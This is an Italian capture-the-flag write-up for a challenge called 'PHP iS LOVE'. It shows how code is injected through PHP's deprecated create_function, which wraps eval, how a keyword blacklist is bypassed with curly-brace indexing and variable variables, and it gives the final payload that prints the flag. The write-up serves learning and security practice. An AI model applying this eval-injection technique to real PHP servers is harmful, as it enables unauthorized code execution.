# PHP iS LOVE

Una nozione importante è la versione di PHP usata. Dagli stessi header si possono ottenere informazioni riguardo il webserver ed il sistema operativo utilizzato dal server. 

Questo web server utilizza la versione 7.1.8, si crea un'istanza locale per controllare il funzionamento, tramite docker:
```sh
docker run -p 8080:80 --rm --name php-is-love -v .:/var/www/html/ php:7.1.8-apache
```
Si accede da http://localhost:8080. 
Le keywords non utilizzabili si possono estrarre su un [file](./dump.log). 


È necessaria questa versione, poiché la vulnerabilità da utilizzare è la funzione ```create_function``` deprecata e rimossa in versioni successive. Questa è un wrapper di ```eval```, e quindi permette di effettuare code injection. 
Ci sono delle implementazioni della funzione per controllare in che modo interagisce con ```eval``` sulla [documentazione](https://www.php.net/manual/en/function.create-function.php) o su un'[implementazione per PHP 8](https://github.com/lombax85/create_function). 
La porzione di codice dentro ```create_function``` importante per questo esercizio è la seguente:
```php
$declaration = sprintf('function &%s(%s) {%s}',$functionName,$args,$body);
eval($declaration);
```

Inserendo una parentesi graffa ```};```, allora viene chiusa la definizione della funzione. Tutto ciò che viene scritto dopo questa parentesi graffa viene eseguito dalla chiamata ad ```eval```. Questo va seguito da un commento ```//``` o ```#``` per eliminare la parentesi graffa finale inserita nella ```sprintf```. Inserendo ```}; print 'hello world';//```, quando viene creata la funzione, viene eseguito questa porzione di codice e stampata a schermo la stringa ```hello world```:
```php
eval('function &...(...) {};print 'hello world';//}');
```

Si può indicizzare un'array usando parentesi graffe e non quadre, nella blacklist. 
Per cui inserendo il seguente ```};print $strings{4};//```, è possibile indicizzare e stampare un qualsiasi elemento degli array definiti:
```php
eval('function &...(...) {};print $strings{4};//}');
```
Si possono avere nomi di variabili, essi stessi variabili, [docs](https://www.php.net/manual/en/language.variables.variable.php), per cui è possibile utilizzare la string ```flag``` così estratta come nome della variabile ```$flag```, per accedere al suo contenuto: ```${$strings{4}}```. 

Per cui la soluzione è:
```php
};print ${$strings{4}};//
```

<!-- Il nome di questa funzione è ```chr(0).lambda_n```, dove ```n``` è un numero che identifica un contatore incrementale.  -->
